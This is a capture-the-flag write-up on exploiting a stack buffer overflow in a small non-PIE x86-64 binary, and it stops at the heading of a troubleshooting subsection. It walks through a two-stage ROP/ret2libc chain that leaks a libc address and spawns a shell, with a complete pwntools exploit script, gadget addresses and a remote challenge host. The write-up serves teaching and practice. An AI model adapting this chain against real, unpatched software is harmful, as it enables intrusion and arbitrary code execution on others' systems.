# Ret2Libc Through a Stack Buffer Overflow

> **Category:** Pwn / Binary Exploitation
> **Architecture:** Linux x86-64
> **Binary:** `pwn`
> **Provided runtime:** glibc 2.31 + matching dynamic loader
> **Technique:** Stack Buffer Overflow → ROP → GOT Leak → Ret2Libc
> **Status:** Solved locally and remotely
> **Author:** Gantosay

---

## Table of Contents

1. [Challenge Overview](#1-challenge-overview)
2. [Files and Environment](#2-files-and-environment)
3. [Initial Binary Reconnaissance](#3-initial-binary-reconnaissance)
4. [Reconstructing the Program](#4-reconstructing-the-program)
5. [Finding the Vulnerability](#5-finding-the-vulnerability)
6. [Understanding the Stack Frame](#6-understanding-the-stack-frame)
7. [Why ROP and Ret2Libc?](#7-why-rop-and-ret2libc)
8. [Useful Addresses and Gadgets](#8-useful-addresses-and-gadgets)
9. [Stage One: Leak a libc Address](#9-stage-one-leak-a-libc-address)
10. [Stage Two: Execute `system("/bin/sh")`](#10-stage-two-execute-systembinsh)
11. [Local Runtime Setup](#11-local-runtime-setup)
12. [Complete Exploit](#12-complete-exploit)
13. [Remote Exploitation over TLS](#13-remote-exploitation-over-tls)
14. [Reconstructed C Source](#14-reconstructed-c-source)
15. [Protection Analysis](#15-protection-analysis)
16. [Troubleshooting and Lessons Learned](#16-troubleshooting-and-lessons-learned)
17. [Final Exploitation Flow](#17-final-exploitation-flow)

---

## 1. Challenge Overview

The challenge ships a small, dynamically linked x86-64 ELF executable together with a matching glibc 2.31 shared library and its dynamic loader. At runtime the program prints a greeting, reads one line of user input into a fixed-size stack buffer, prints a farewell message, and exits.

The bug is a classic **stack-based buffer overflow**: the program reserves a 32-byte local buffer but asks `fgets()` to read up to `0x60` (96) bytes into it.

The binary has no stack canary and is not position-independent (PIE is disabled), so every code address inside the executable is a fixed constant. The stack itself is non-executable (NX is enabled), which rules out the "drop shellcode on the stack" approach used in simpler challenges. Instead, the exploit builds a two-stage **Return-Oriented Programming (ROP)** chain that turns the overflow into a full **ret2libc**:

1. Call `puts(puts@got)` to leak the resolved runtime address of `puts` from the Global Offset Table.
2. Return to `main()` so a second payload can be supplied over the same connection.
3. Derive the libc base address from the leaked pointer.
4. Call `system("/bin/sh")` using offsets computed from the supplied libc.

The exploit logic is identical locally and remotely — only the transport (a local process under the supplied loader vs. a TLS socket) differs.

---

## 2. Files and Environment

The challenge files used during analysis:

```text
challenge/
├── pwn              # Vulnerable x86-64 ELF
├── libc-2.31.so     # Supplied glibc
├── ld-2.31.so       # Matching dynamic loader
├── exploit.py       # Exploit script
└── README.md        # This write-up
```

Tools used throughout this analysis:

- `file`, `readelf`, `objdump`, `strings`, `nm`
- `checksec` (optional convenience wrapper)
- `gdb` / `pwndbg` (optional, for dynamic confirmation)
- Python 3 + Pwntools

```bash
python3 -m pip install pwntools
file pwn libc-2.31.so ld-2.31.so
```

All three files are 64-bit x86-64 ELF objects, confirmed with `file`.

---

## 3. Initial Binary Reconnaissance

### 3.1 ELF header

```bash
readelf -h pwn
```

```text
Type: EXEC (Executable file)
Entry point address: 0x400550
```

The ELF type is `EXEC`, not `DYN`. This confirms the executable is **non-PIE**: its code and data addresses are fixed ahead of time by the linker and remain identical across every run, even while ASLR still randomizes the stack, heap, and shared-library base addresses. This is the property that lets every main-binary address used later in this write-up be hardcoded as a plain constant.

### 3.2 Program headers

```bash
readelf -lW pwn
```

```text
GNU_STACK   ... RW   0x10
GNU_RELRO   0x0000000000600e10 ... R   0x1
```

* `GNU_STACK` is `RW` but **not** marked executable (`E` is absent) — this is how NX is enforced for stack memory on this binary.
* `GNU_RELRO` is present, but the `DT_FLAGS`/`BIND_NOW` marker that would force eager binding is absent from the dynamic section (`readelf -d pwn` lists no `BIND_NOW`/`FLAGS` tag enabling it). The combination of "`GNU_RELRO` present, lazy binding still active" is what `checksec`-style tools report as **Partial RELRO**: the GOT region is relocated into a read-only segment only after the program starts, but entries are still resolved lazily on first call, which is exactly the behavior this exploit relies on — the `puts` GOT slot must already be filled in before we read it.

### 3.3 Dynamic relocations (the GOT entries)

```bash
readelf -rW pwn
```

```text
Offset             Type                 Symbol
0000000000601018   R_X86_64_JUMP_SLOT   puts@GLIBC_2.2.5
0000000000601020   R_X86_64_JUMP_SLOT   fgets@GLIBC_2.2.5
0000000000601028   R_X86_64_JUMP_SLOT   setvbuf@GLIBC_2.2.5
```

```text
puts@got = 0x601018
```

This is the single most important address in the whole exploit: once the dynamic linker resolves `puts` on its first call, this 8-byte slot holds the real, ASLR-affected address of `puts()` inside libc. Reading it is equivalent to reading libc's own address space.

### 3.4 Imported functions and local symbols

```bash
readelf -sW pwn
nm -C pwn | grep ' T '
```

```text
0000000000400637 T init
0000000000400698 T main
```

The binary is not stripped, so `main` and a small `init` helper are both named in the symbol table. Imports are limited to `puts`, `fgets`, and `setvbuf` — a minimal surface consistent with a small, purpose-built CTF binary.

### 3.5 Strings and the `.rodata` layout

```bash
objdump -s -j .rodata pwn
```

```text
Contents of section .rodata:
 400770 01000200 00000000 476c6164 20746f20  ........Glad to
 400780 6d656574 20796f75 20616761 696e2157  meet you again!W
 400790 68617420 75206272 696e6720 746f206d  hat u bring to m
 4007a0 65207468 69732074 696d653f 004f6b2e  e this time?.Ok.
 4007b0 53656520 796f7521 00                 See you!.
```

Two NUL-terminated strings sit back to back:

```text
"Glad to meet you again!What u bring to me this time?"
"Ok.See you!"
```

Each is printed by its own `puts()` call, which appends the trailing newline itself — there is no `\n` baked into either literal. The first string is also what `sendlineafter()` will later match against (`b"this time?"`) to know exactly when the prompt has arrived.

---

## 4. Reconstructing the Program

The original source was not provided with the challenge. Based on the disassembly, the imported symbols, the embedded strings, and the System V AMD64 calling convention observed at each call site, the following is a **reconstruction** of the relevant behavior — not a claim that it is byte-identical to the author's original source.

```c
#include <stdio.h>

void init(void)
{
    setvbuf(stderr, NULL, _IONBF, 0);
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stdin,  NULL, _IONBF, 0);
}

int main(void)
{
    char buffer[32];

    init();

    puts("Glad to meet you again!What u bring to me this time?");

    fgets(buffer, 0x60, stdin);

    puts("Ok.See you!");

    return 0;
}
```

### Why `init()` matters

The disassembly of `init()` shows three back-to-back calls to `setvbuf()`, each passing a different standard stream:

```asm
; stream = stderr
mov  rax, [rip+0x200a1e]   ; rax = stderr
mov  ecx, 0                ; size = 0
mov  edx, 2                ; mode = 2  (_IONBF)
mov  esi, 0                ; buf  = NULL
mov  rdi, rax              ; arg1 = stream
call setvbuf@plt
```

(the same four-instruction pattern repeats for `stdout` at `0x601040` and `stdin` at `0x601050`). Decoding the System V argument registers (`rdi, rsi, rdx, rcx` → `stream, buf, mode, size`) gives exactly `setvbuf(stream, NULL, 2, 0)`. On this glibc, `_IONBF` (fully unbuffered I/O) is defined as `2`, matching the literal `0xba 02 00 00 00` (`mov edx, 2`) seen in the disassembly.

Disabling buffering on all three standard streams is a common pattern in interactive pwn challenges: it guarantees that prompts and leaked data reach the socket immediately, with no stdio buffer waiting to fill up or to be flushed — which matters a great deal for an exploit that parses output byte-for-byte, as stage one does here.

---

## 5. Finding the Vulnerability

The vulnerable operation, reduced to its essentials:

```c
char buffer[32];
fgets(buffer, 0x60, stdin);
```

`buffer` has room for exactly 32 bytes. `fgets()`'s contract is to read **at most `n - 1`** input characters and then append a single terminating NUL. With `n = 0x60` (96 decimal), that means up to **95 bytes of attacker data**, plus the NUL, can be written — more than double what the 32-byte destination actually has:

```text
Destination capacity : 32 bytes
fgets() size argument: 96 bytes   (0x60)
Maximum writable data: 95 bytes + 1 NUL
```

This is a textbook stack-based buffer overflow: supplying more than 32 bytes of input overwrites whatever sits immediately above `buffer` on the stack — first the saved frame pointer, then the saved return address, and beyond that, further stack-resident data that a sufficiently long ROP chain can still use.

---

## 6. Understanding the Stack Frame

The full disassembly of `main` (`objdump -d -M intel pwn`), unmodified:

```asm
0000000000400698 <main>:
  400698: 55                   push   rbp
  400699: 48 89 e5             mov    rbp,rsp
  40069c: 48 83 ec 20          sub    rsp,0x20

  4006a0: b8 00 00 00 00       mov    eax,0x0
  4006a5: e8 8d ff ff ff       call   400637 <init>

  4006aa: 48 8d 3d c7 00 00 00 lea    rdi,[rip+0xc7]        ; "Glad to meet..."
  4006b1: e8 6a fe ff ff       call   400520 <puts@plt>

  4006b6: 48 8b 15 93 09 20 00 mov    rdx,QWORD PTR [rip+0x200993]  ; stdin
  4006bd: 48 8d 45 e0          lea    rax,[rbp-0x20]
  4006c1: be 60 00 00 00       mov    esi,0x60
  4006c6: 48 89 c7             mov    rdi,rax
  4006c9: e8 62 fe ff ff       call   400530 <fgets@plt>

  4006ce: 48 8d 3d d8 00 00 00 lea    rdi,[rip+0xd8]        ; "Ok.See you!"
  4006d5: e8 46 fe ff ff       call   400520 <puts@plt>

  4006da: b8 00 00 00 00       mov    eax,0x0
  4006df: c9                   leave
  4006e0: c3                   ret
```

### 6.1 Function prologue

```asm
push rbp        ; save caller's frame pointer
mov  rbp, rsp   ; establish the new frame pointer
sub  rsp, 0x20  ; reserve 0x20 (32) bytes of local stack space
```

This is a plain, unoptimized (`-O0`) GCC prologue: `rbp` stays fixed for the rest of the function, so every local offset below can be reasoned about as a constant relative to `rbp`.

The buffer's address is computed explicitly just before the vulnerable call:

```asm
lea rax, [rbp-0x20]
```

confirming `buffer = rbp - 0x20` directly from the disassembly, with no guessing involved.

### 6.2 Decoding the `fgets()` call site

The System V AMD64 ABI passes the first six integer/pointer arguments in fixed registers:

| Argument | Register |
|---|---|
| 1 | `RDI` |
| 2 | `RSI` |
| 3 | `RDX` |
| 4 | `RCX` |
| 5 | `R8` |
| 6 | `R9` |

`fgets()`'s C signature is `char *fgets(char *s, int size, FILE *stream);`, so by the time `call fgets@plt` executes, the instructions immediately before it have set up:

```text
mov rdx, [rip+0x200993]   ; RDX = stdin         (3rd arg: stream)
lea rax, [rbp-0x20]       ; RAX = &buffer
mov esi, 0x60             ; RSI = 0x60 = 96     (2nd arg: size)
mov rdi, rax              ; RDI = &buffer       (1st arg: s)
```

Reading the three argument registers at the call site reconstructs the exact source-level call with no ambiguity:

```c
fgets(buffer, 96, stdin);
```

### 6.3 Function epilogue

```asm
leave
ret
```

`leave` is semantically:

```asm
mov rsp, rbp
pop rbp
```

which collapses the current frame back to the caller's, after which `ret` pops the 8 bytes now sitting at `rsp` into `RIP`. Because the overflow can reach both the saved `rbp` slot and the saved return-address slot, this `ret` is exactly where the attacker gets to choose the next instruction executed.

### 6.4 Calculating the offset to the saved return address

The stack layout of this specific frame, growing from low to high addresses:

```text
Higher addresses
+----------------------------+
| Saved return address       |  8 bytes   <- what we want to control
+----------------------------+
| Saved RBP                  |  8 bytes
+----------------------------+
| buffer[32]                 | 32 bytes   <- fgets() writes here
+----------------------------+
Lower addresses
```

Summing the buffer and the saved frame pointer gives the distance from the start of `buffer` to the saved return address:

```text
  32 bytes  (buffer)
+  8 bytes  (saved RBP)
-----------------------
  40 bytes  (offset to saved RIP)
```

```python
offset = 40
```

The first 40 bytes of any payload therefore fill the buffer and overwrite the saved `RBP` (its value is irrelevant to this exploit — any 8 bytes work, since nothing ever dereferences the old `RBP` again before the function returns). Everything from byte 40 onward lands on, and past, the saved return address. For a binary without accompanying source or debug symbols, this offset should always be confirmed independently with a cyclic pattern in a debugger; here it follows directly, and unambiguously, from the observed `sub rsp, 0x20` / `lea rax, [rbp-0x20]` pair.

---

## 7. Why ROP and Ret2Libc?

`GNU_STACK` for this binary is `RW` only — **NX is enabled** — so writing shellcode into the overflowed buffer and jumping to it, the approach that works for a `ret2shellcode` challenge, is not an option here: the CPU will refuse to execute code from that page.

The standard answer to "I control `RIP` but can't execute injected code" is **Return-Oriented Programming (ROP)**: instead of injecting new instructions, the attacker reuses short instruction sequences that already exist in the binary's own executable memory (*gadgets*), most of them ending in `ret`, and chains them by placing their addresses on the stack. Each `ret` pops the next gadget address and jumps to it, effectively turning the stack into a program counter.

Carried to its natural conclusion, this becomes **ret2libc**: rather than stitching together tiny gadgets to build arbitrary logic, the chain calls whole, already-loaded libc functions — here, first `puts()` to leak an address, then `system()` to get a shell. The plan:

1. Build a ROP chain that calls `puts(puts@got)`.
2. Parse the leaked pointer to recover the runtime address of `puts` in libc.
3. Subtract the known static offset of `puts` within the supplied libc to get the libc base.
4. Build a second ROP chain that calls `system("/bin/sh")` using offsets computed from that base.

---

## 8. Useful Addresses and Gadgets

### 8.1 Main executable (non-PIE — fixed addresses)

| Item | Address |
|---|---:|
| `main` | `0x400698` |
| `puts@plt` | `0x400520` |
| `puts@got` | `0x601018` |
| `pop rdi ; ret` | `0x400753` |
| `ret` | `0x40050e` |

Because the executable is non-PIE, every one of these addresses is identical across every run of the binary — local or remote — as long as the exact same `pwn` binary is in use.

### 8.2 Supplied libc 2.31 (offsets, not absolute addresses)

| Item | Offset |
|---|---:|
| `puts` | `0x84420` |
| `system` | `0x52290` |
| `"/bin/sh"` | `0x1b45bd` |

```bash
readelf -sW libc-2.31.so | grep -E ' puts@@| system@@'
strings -a -t x libc-2.31.so | grep '/bin/sh'
```

These values only become real runtime addresses once added to the libc base computed in [Section 9.4](#94-calculating-the-libc-base).

### 8.3 `pop rdi ; ret` — a gadget hiding inside another instruction

The gadget the exploit needs is `pop rdi ; ret`, used to load a single 64-bit argument into `RDI` before calling a libc function. Searching the clean, instruction-aligned disassembly of this binary does not turn up such a gadget as its own standalone instruction — but one exists anyway, one byte *into* an existing instruction inside `__libc_csu_init`'s register-restoring epilogue:

```asm
  400746: 48 83 c4 08          add    rsp,0x8
  40074a: 5b                   pop    rbx
  40074b: 5d                   pop    rbp
  40074c: 41 5c                pop    r12
  40074e: 41 5d                pop    r13
  400750: 41 5e                pop    r14
  400752: 41 5f                pop    r15
  400754: c3                   ret
```

Read linearly, `41 5f` at `0x400752` decodes as a single two-byte instruction, `pop r15` (`41` is the `REX.B` prefix that extends the register field to the `r8`–`r15` range; `5f` is the base `pop r9`-style opcode `58+7`). But the CPU does not care where a disassembler's listing starts — it only cares where `RIP` points when it begins fetching. If execution is redirected to **`0x400753`** instead of `0x400752`, the leading `41` prefix byte is simply skipped, and the single remaining byte `5f` is decoded on its own as the *unprefixed* instruction `pop rdi`:

```asm
  400753: 5f    pop  rdi
  400754: c3    ret
```

```text
pop_rdi = 0x400753
```

This is a well-known and perfectly legitimate ROP technique: x86(-64) instructions are variable-length and have no alignment requirement, so a useful gadget can begin at any byte offset inside an existing, unrelated instruction — including one byte into the middle of a `pop r15` that the compiler never intended to be reused this way.

### 8.4 The standalone `ret` gadget (for stack alignment)

```asm
  40050e: c3    ret
```

This single byte lives at the tail of `_init`:

```asm
0000000000400500 <_init> (tail):
  400506: 48 83 c4 08          add    rsp,0x8
  40050e: c3                   ret
```

It is used purely as an alignment shim immediately after the hijacked return — see [Section 16.5](#165-why-use-a-separate-ret-gadget) for why the System V AMD64 ABI makes this necessary.

---

## 9. Stage One: Leak a libc Address

The first ROP chain's goal, expressed at the C level, is:

```c
puts((char *)puts_got);
```

### 9.1 PLT vs. GOT, briefly

The **PLT (Procedure Linkage Table)** holds small stub routines used to reach dynamically linked functions. The **GOT (Global Offset Table)** holds the addresses those stubs actually jump through. Before the first call to a lazily-bound function, its GOT slot points back into the PLT's own resolver stub; after the dynamic linker resolves the symbol on that first call, the slot is overwritten with the function's real address inside the loaded shared library — and stays that way for the remainder of the program's life.

```text
puts@got = 0x601018     ; holds the *resolved* runtime address of puts(), after first use
puts@plt = 0x400520     ; the callable stub that invokes puts()
```

Calling `puts@plt` with `puts@got` as its single argument makes `puts()` treat the **8 raw bytes stored at that GOT address** as a C string: it prints the pointer value itself (interpreted byte-by-byte as ASCII) until it hits a NUL, then appends a newline. On a typical x86-64 userspace pointer, the top two bytes of the canonical 64-bit address are `0x0000`, so the printed "string" is naturally short — this is exactly why stage one expects a leak of at most a handful of bytes, not a full 8.

### 9.2 Building the stage-one chain

Conceptually, from offset 40 of the payload onward, the stack needs to contain:

```text
Offset 40 : 0x40050e   ret                      (alignment, see 16.5)
Offset 48 : 0x400753   pop rdi ; ret
Offset 56 : 0x601018   value popped into RDI -> &puts@got
Offset 64 : 0x400520   puts@plt
Offset 72 : 0x40050e   ret                      (alignment again, before returning to main)
Offset 80 : 0x400698   main
```

Execution unrolls as follows once `main`'s own `ret` fires:

1. Control lands on the standalone `ret` at `0x40050e`. It pops the next QWORD (`pop_rdi`'s address) into `RIP` and advances the stack pointer by 8 — its sole purpose here is to consume one slot and keep the stack 16-byte aligned for the call that follows.
2. `pop rdi ; ret` fires: `RDI` is loaded with `puts@got` (`0x601018`), and the gadget's own `ret` transfers control to the next stack value.
3. `puts@plt` is reached with `RDI = &puts@got`. The PLT stub (already resolved from the program's own earlier, implicit lazy binding, or resolved right here on first use) calls the real `puts()` in libc with that pointer.
4. `puts()` prints the raw bytes stored at the GOT slot — the actual runtime address of `puts()` itself — followed by a newline, and returns.
5. The chain reaches another `ret`, consumed purely for alignment, and finally returns into `main` — giving the program a second, fresh pass through `fgets()` so a second payload can be sent over the same connection.

### 9.3 Receiving and parsing the leak

```python
io.sendlineafter(b"this time?", payload1)
io.recvuntil(b"Ok.See you!\n")
leak_line = io.recvline(timeout=5).rstrip(b"\n")
puts_leak = u64(leak_line.ljust(8, b"\x00"))
```

The exploit first consumes the farewell message `main` printed on its way out the first time (`"Ok.See you!\n"`), so that the very next line read is unambiguously the one `puts(puts@got)` produced from inside the ROP chain. `ljust(8, b"\x00")` pads the (usually fewer than 8) leaked bytes up to a full QWORD so `u64()` can unpack it as a little-endian 64-bit integer.

### 9.4 Calculating the libc base

The supplied libc's own symbol table gives the static offset of `puts` from its library base:

```text
puts_offset = 0x84420
```

Since the leaked value is `libc_base + puts_offset`, rearranging gives the base directly:

```text
libc_base = puts_leak - puts_offset
```

In Pwntools:

```python
libc.address = puts_leak - libc.symbols["puts"]
```

Assigning `libc.address` rebases every symbol inside the loaded `ELF` object for `libc-2.31.so`, so every subsequent `libc.symbols[...]` / `libc.search(...)` lookup already returns a real, runtime-correct address. As a quick sanity check, a legitimate shared-library base on Linux is always page-aligned (its lowest 12 bits are zero):

```python
if libc.address & 0xfff:
    log.warning("Calculated libc base is not page-aligned; check the leak")
```

A non-zero result here almost always means a truncated/contaminated leak or a libc-version mismatch, not a real base address.

---

## 10. Stage Two: Execute `system("/bin/sh")`

With a correct libc base, the runtime addresses of `system()` and the `"/bin/sh"` string both become simple additions:

```python
system_addr = libc.symbols["system"]
binsh_addr  = next(libc.search(b"/bin/sh\x00"))
```

The intended effect, at the C level, is:

```c
system("/bin/sh");
```

On x86-64, that one argument goes in `RDI`, so the second chain is structurally identical to the first, just with different targets:

```text
Offset 40 : 0x40050e        ret               (alignment)
Offset 48 : 0x400753        pop rdi ; ret
Offset 56 : binsh_addr      value popped into RDI -> "/bin/sh"
Offset 64 : system_addr     system()
```

1. The 40-byte prefix fills the buffer and saved `RBP`, reaching the saved return address.
2. The standalone `ret` is consumed purely to restore 16-byte stack alignment.
3. `pop rdi ; ret` loads the address of `"/bin/sh"` into `RDI`.
4. Control falls through to `system()` itself, with `RDI` already pointing at a valid, NUL-terminated `"/bin/sh"` string inside the mapped libc image.

At the instant `system()`'s own prologue executes:

```text
RDI = address of "/bin/sh"
RIP = address of system()
```

— which is exactly the machine-level state a normal C call to `system("/bin/sh")` would produce. `system()` forks a shell to run the given command line, and since the command here is simply `/bin/sh`, the result is an interactive shell wired to the same socket (or pipe) the exploit is already holding.

```python
io.sendlineafter(b"this time?", payload2)
io.interactive()
```

---

## 11. Local Runtime Setup

The first local attempt failed for an environment reason, not an exploit-logic reason: the host machine's default dynamic loader and default `libc.so.6` do not match the challenge's `libc-2.31.so`, and a binary dynamically linked against one glibc build will reliably misbehave (or outright refuse to run) under a different one.

The challenge supplies its own matching loader, `ld-2.31.so`, specifically so that the exact same libc build used remotely can also be reproduced locally. The binary itself requests the library by the conventional name `libc.so.6`, so a symlink has to exist pointing at the actual supplied file:

```bash
ln -s libc-2.31.so libc.so.6
chmod +x pwn ld-2.31.so
```

Invoking the binary through the supplied loader, explicitly, forces it to resolve `libc.so.6` from a chosen directory instead of the system's default search path:

```bash
./ld-2.31.so --library-path . ./pwn
```

The equivalent in Pwntools:

```python
io = process(["./ld-2.31.so", "--library-path", ".", "./pwn"])
```

This loader invocation is strictly a **local testing convenience**. The remote service runs inside its own container with its own matching runtime already in place; the remote exploit never touches `ld-2.31.so` at all — it only reads `libc-2.31.so` locally to compute symbol *offsets*, then applies those offsets to whatever base address the leak from stage one reveals on the actual remote process.

---

## 12. Complete Exploit

```python
#!/usr/bin/env python3
from pwn import *
import os

# ------------------------------------------------------------------
# Context / target configuration
# ------------------------------------------------------------------

context.update(arch='amd64', os='linux', log_level='info')

binary = './pwn'
libc_path = './libc-2.31.so'
loader = './ld-2.31.so'

host = 'da814012dd2ec3ef25bf5919.tcp-ctf2.dasctf.com'
port = 9999

local = True   # flip to False to hit the remote service

elf = ELF(binary)
libc = ELF(libc_path)

# ------------------------------------------------------------------
# Connect
# ------------------------------------------------------------------

if local:
    # the binary wants "libc.so.6" on its loader search path
    if not os.path.exists('libc.so.6'):
        os.symlink(libc_path, 'libc.so.6')

    os.chmod(binary, 0o755)
    os.chmod(loader, 0o755)

    io = process([loader, '--library-path', '.', binary])
else:
    io = remote(host, port, ssl=True, sni=host)

# ------------------------------------------------------------------
# Known-good constants (derived from static analysis, see sections 6-8)
# ------------------------------------------------------------------

offset   = 40           # buffer (32) + saved RBP (8) -> saved return address
pop_rdi  = 0x400753      # one byte into "pop r15 ; ret" -> "pop rdi ; ret"
ret      = 0x40050e      # bare ret, tail of _init, used for stack alignment
main     = 0x400698
puts_plt = 0x400520
puts_got = 0x601018

# ------------------------------------------------------------------
# Stage 1: leak puts@libc via puts(puts@got), then return to main
# ------------------------------------------------------------------

log.info('stage 1: leaking puts()')

payload  = b'A' * offset
payload += p64(ret)        # 16-byte stack alignment before the call
payload += p64(pop_rdi)
payload += p64(puts_got)   # RDI = &puts@got
payload += p64(puts_plt)   # puts(puts@got)
payload += p64(ret)        # alignment again before falling into main
payload += p64(main)       # give the program a second input prompt

io.sendlineafter(b'this time?', payload)
io.recvuntil(b'Ok.See you!\n')

leak = io.recvline(timeout=5).rstrip(b'\n')
if not leak:
    log.error('no libc leak received')

puts_leak = u64(leak.ljust(8, b'\x00'))
log.success('puts leak : %#x' % puts_leak)

# ------------------------------------------------------------------
# Calculate libc base and target addresses
# ------------------------------------------------------------------

libc.address = puts_leak - libc.symbols['puts']

if libc.address & 0xfff:
    log.warning('calculated libc base is not page-aligned; check the leak')

log.success('libc base : %#x' % libc.address)

system_addr = libc.symbols['system']
binsh_addr  = next(libc.search(b'/bin/sh\x00'))

log.success('system()  : %#x' % system_addr)
log.success('"/bin/sh" : %#x' % binsh_addr)

# ------------------------------------------------------------------
# Stage 2: ret2libc -> system("/bin/sh")
# ------------------------------------------------------------------

log.info('stage 2: executing system("/bin/sh")')

payload  = b'A' * offset
payload += p64(ret)        # alignment
payload += p64(pop_rdi)
payload += p64(binsh_addr) # RDI = "/bin/sh"
payload += p64(system_addr)

io.sendlineafter(b'this time?', payload)

# ------------------------------------------------------------------
# Interactive shell
# ------------------------------------------------------------------

io.interactive()
```

### Local run

```bash
python3 exploit.py
```

(with `local = True` at the top of the script)

### Remote run

Set `local = False`, confirm `host` / `port` match the live target.

---

## 13. Remote Exploitation over TLS

Once the exploit was confirmed to work locally, the same two-stage chain was pointed at the remote service.

```text
Host:      da814012dd2ec3ef25bf5919.tcp-ctf2.dasctf.com
Port:      9999
Transport: TLS
SNI:       da814012dd2ec3ef25bf5919.tcp-ctf2.dasctf.com
```

In Pwntools:

```python
remote(host, port, ssl=True, sni=host)
```

which is equivalent to the raw `ncat` invocation:

```bash
ncat --ssl \
     --ssl-servername da814012dd2ec3ef25bf5919.tcp-ctf2.dasctf.com \
     da814012dd2ec3ef25bf5919.tcp-ctf2.dasctf.com \
     9999
```

The key distinction from the local run is that the remote service does **not** use the locally supplied loader at all — that loader only exists to reproduce the correct runtime on the analyst's own machine. The remote exploit still needs the local `libc-2.31.so` file, but purely to compute **offsets** (`puts`, `system`, `"/bin/sh"`); the actual base address is always derived fresh from whatever the live process leaks in stage one. The successful leak and resulting shell on this target is itself the confirmation that the remote service really is running the same glibc 2.31 build the challenge supplied.

```text
Connect over TLS
      │
      ▼
Send stage-one overflow
      │
      ▼
Leak puts@libc
      │
      ▼
Calculate remote libc base
      │
      ▼
Return to main
      │
      ▼
Send stage-two overflow
      │
      ▼
Call system("/bin/sh")
      │
      ▼
Interactive shell
```

After the shell was obtained, the flag was read from the challenge environment; the flag itself is intentionally not reproduced in this write-up.

---

## 14. Reconstructed C Source

Reproduced here again as a single reference point. This remains a reconstruction based on observed binary behavior, not the original source file.

```c
#include <stdio.h>

void init(void)
{
    setvbuf(stderr, NULL, _IONBF, 0);
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stdin,  NULL, _IONBF, 0);
}

int main(void)
{
    char buffer[32];

    init();

    puts("Glad to meet you again!What u bring to me this time?");

    // Vulnerability:
    // buffer is 32 bytes, but fgets() can write up to
    // 95 input bytes plus its terminating NUL.
    fgets(buffer, 0x60, stdin);

    puts("Ok.See you!");

    return 0;
}
```

### Building a similarly vulnerable binary

A compiler invocation that requests broadly similar properties:

```bash
gcc challenge.c -o pwn-rebuilt \
    -O0 \
    -fno-stack-protector \
    -fno-omit-frame-pointer \
    -fno-pie -no-pie \
    -U_FORTIFY_SOURCE -D_FORTIFY_SOURCE=0 \
    -Wl,-z,relro \
    -Wl,-z,lazy
```

This is meant to produce a *comparable* vulnerable program, not a byte-for-byte reproduction. Compiler version, linker version, and distribution defaults all affect instruction layout and addresses, so a locally rebuilt binary should never be assumed to share gadget addresses or offsets with the original challenge binary — always re-derive them from the actual target file.

---

## 15. Protection Analysis

| Protection | Status | Evidence / implication |
|---|---|---|
| Architecture | x86-64 | ELF64 executable |
| PIE | Disabled | ELF type is `EXEC`; code addresses are fixed |
| NX | Enabled | `GNU_STACK` segment is not executable |
| Stack Canary | Not present | No canary-check instrumentation around `main`'s epilogue |
| RELRO | Partial | `GNU_RELRO` segment exists, but lazy binding (`BIND_NOW`) is not enabled |
| ASLR | Environment-dependent | Shared-library, heap, and stack base addresses are randomized when the host/container enables it |

### Why each one matters here

**No PIE** — every address inside the main executable (`main`, `puts@plt`, both gadgets) is a fixed constant that can simply be hardcoded in the exploit, with no leak required for the *binary's own* code.

**No stack canary** — the overflow can walk straight through the saved frame pointer into the saved return address with no integrity check to trip first.

**NX enabled** — injected stack bytes cannot be executed directly, which is exactly why this write-up reuses existing executable code (ROP) rather than writing shellcode.

**ASLR (on the libc/stack side)** — the libc base is unpredictable at each run, which is precisely the uncertainty the stage-one GOT leak is designed to remove.

**Partial RELRO** — the GOT is relocated into a read-only-after-startup segment, but entries are still filled in lazily on first use. This exploit only *reads* the `puts` GOT entry (it never needs to overwrite a GOT slot), so Partial RELRO neither helps nor hinders the chosen approach — a GOT-overwrite style exploit would behave differently here, but that is not the technique used.

---

## 16. Troubleshooting and Lessons Learned

### 16.1 Local process exits with code 127

An early local run exited before the prompt ever appeared. The cause was environmental, not the payload: the host's default loader could not run a binary linked against glibc 2.31 when that build was not the system default. The fix was always to invoke the binary explicitly through the supplied loader (`./ld-2.31.so --library-path . ./pwn`) and to make sure `libc.so.6` resolves to the supplied `libc-2.31.so`.

### 16.2 `EOFError` while waiting for the prompt

Pwntools raises `EOFError` from `recvuntil()` / `sendlineafter()` when the remote end closes the connection before the expected delimiter ever arrives. Before assuming the payload itself is wrong, always check the process's actual exit status and any stderr output — in this case, the exit was a direct consequence of the loader problem above, not of a bad offset or a bad gadget address.

### 16.3 The leaked libc base is not page-aligned

A non-page-aligned result after `libc.address = puts_leak - libc.symbols['puts']` usually traces back to one of:

- The exploit read something other than the actual leak line (output order got mixed up).
- The leak was truncated by `recvline()` hitting a shorter line than expected, or contaminated by other program output.
- `libc.symbols['puts']` was read from the wrong libc file.
- The remote service is not actually running the same libc build that was supplied.

A real shared-library base is always page-aligned (its low 12 bits are zero) — this single check catches most of these mistakes immediately.

### 16.4 The leak works, but the second stage fails

If stage one succeeds but `system("/bin/sh")` does not produce a shell, check in order:

- Did the first ROP chain actually land back on `main` (and not crash one instruction before it)?
- Is the program's second prompt being consumed with the *same* delimiter as the first (`b"this time?"`)?
- Does the remote libc genuinely match the locally supplied one (the stage-one leak answers this, but double-check the arithmetic)?
- Are `system_addr` and `binsh_addr` computed **after** `libc.address` has actually been assigned?
- Is the stack correctly aligned at the `call` into `system()` — see the next item.

### 16.5 Why use a separate `ret` gadget?

The System V AMD64 ABI requires `RSP` to be 16-byte aligned **at the point a `call` instruction executes** inside the callee (equivalently, `RSP % 16 == 8` immediately after entry, once the return address itself has been pushed). Some glibc internals — most notably routines that use SSE instructions requiring 16-byte-aligned operands — will crash with no obvious reason if this invariant is violated by a ROP chain that returns straight into them with the wrong parity.

Each ROP "frame" here (`gadget address`, optional `data`) advances the stack by a whole number of 8-byte slots, and the original overflow begins from whatever alignment `main`'s own `ret` happens to leave things in. Inserting one extra, otherwise-unnecessary `ret` before the real call simply consumes one more 8-byte slot, flipping the parity back to what `system()` (and, in the first chain, `puts()`) expects. It is a one-byte gadget doing pure stack bookkeeping — nothing about its semantics matters beyond the fact that it consumes exactly 8 bytes and transfers control onward.

### 16.6 Why return to `main` instead of just letting the program exit?

